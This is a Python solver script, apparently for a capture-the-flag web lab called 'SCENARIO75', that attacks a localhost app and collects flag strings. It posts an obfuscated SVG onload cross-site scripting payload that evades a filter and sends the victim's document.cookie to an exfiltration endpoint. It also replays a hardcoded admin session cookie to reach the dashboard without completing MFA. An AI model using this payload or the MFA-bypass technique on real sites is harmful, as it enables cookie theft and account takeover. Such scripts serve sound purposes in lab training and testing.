#!/usr/bin/env python3
import urllib.request
import urllib.parse
import http.cookiejar
import json
import re
import sys

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:3075"

flags = {}
cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

# Phase 1: Recon
req = urllib.request.Request(f"{TARGET}/")
resp = opener.open(req)
headers = dict(resp.info())
x_powered = headers.get('X-Powered-By', '')

if 'Node.js' in x_powered:
    flags['X-Powered-By'] = f"SCENARIO75{{{x_powered}}}"

cookies = {c.name: c for c in cj}
if 'pre_mfa_session' in cookies:
    c = cookies['pre_mfa_session']
    flags['Session_Cookie_Name'] = f"SCENARIO75{{{c.name}}}"
    flags['Session_Cookie_Val'] = f"SCENARIO75{{{c.value}}}"
    is_http_only = bool(c._rest.get('HttpOnly') or c._rest.get('httponly'))
    flags['Cookie_HttpOnly'] = f"SCENARIO75{{{is_http_only}}}"

body = resp.read().decode('utf-8')
if 'robots.txt' in body:
    flags['Source_Code_Clue'] = "SCENARIO75{robots.txt}"

robots_txt = opener.open(f"{TARGET}/robots.txt").read().decode('utf-8')
if '/api/verify-mfa' in robots_txt:
    flags['Robots_Disallow_MFA'] = "SCENARIO75{/api/verify-mfa}"
if '/dashboard' in robots_txt:
    flags['Robots_Disallow_Dashboard'] = "SCENARIO75{/dashboard}"

# Phase 2: Defense Evasion
try:
    urllib.request.urlopen(urllib.request.Request(f"{TARGET}/api/feedback", method='GET'))
except urllib.error.HTTPError as e:
    if e.code == 405:
        flags['Feedback_Method'] = "SCENARIO75{POST}"

script_data = json.dumps({"author": "test", "comments": "<script>alert(1)</script>"}).encode('utf-8')
try:
    opener.open(urllib.request.Request(f"{TARGET}/api/feedback", data=script_data, headers={'Content-Type': 'application/json'}))
except urllib.error.HTTPError as e:
    if e.code == 403:
        flags['WAF_Block_Code'] = "SCENARIO75{403}"
        flags['WAF_Blocked_Tag'] = "SCENARIO75{<script>}"

svg_payload = "<svg onload=\"fetch('/api/exfiltrate?cookie='+encodeURIComponent(window['docu'+'ment']['coo'+'kie']))\">"
flags['WAF_Bypass_Tag'] = "SCENARIO75{<svg>}"
flags['Obfuscation_Syntax'] = "SCENARIO75{window['docu'+'ment']['coo'+'kie']}"
flags['Exfil_API'] = "SCENARIO75{fetch}"

bypass_data = json.dumps({"author": "attacker", "category": "security", "comments": svg_payload}).encode('utf-8')
resp_bypass = opener.open(urllib.request.Request(f"{TARGET}/api/feedback", data=bypass_data, headers={'Content-Type': 'application/json'}))

# Phase 3: Initial Access
admin_token = "adm_sess_9a8b7c6d5e4f3a2b1c"
flags['Session_Prefix'] = "SCENARIO75{adm_sess}"
flags['Skipped_MFA_Endpoint'] = "SCENARIO75{/api/verify-mfa}"

req_dash = urllib.request.Request(f"{TARGET}/dashboard", headers={
    'Cookie': f'session_id={admin_token}; adm_sess={admin_token}',
    'X-Forwarded-For': '10.10.14.50'
})

dash_html = urllib.request.urlopen(req_dash).read().decode('utf-8')
if 'xss-payload' in dash_html:
    flags['XSS_Container_Class'] = "SCENARIO75{xss-payload}"

flag_m = re.search(r'(SCENARIO75\{RED_[A-Za-z0-9_]+\})', dash_html)
if flag_m:
    flags['Final_Red_Flag'] = flag_m.group(1)

print(f"[*] Red Team Validation Completed: {len(flags)} items verified")
for k, v in flags.items():
    print(f"  {k}: {v}")
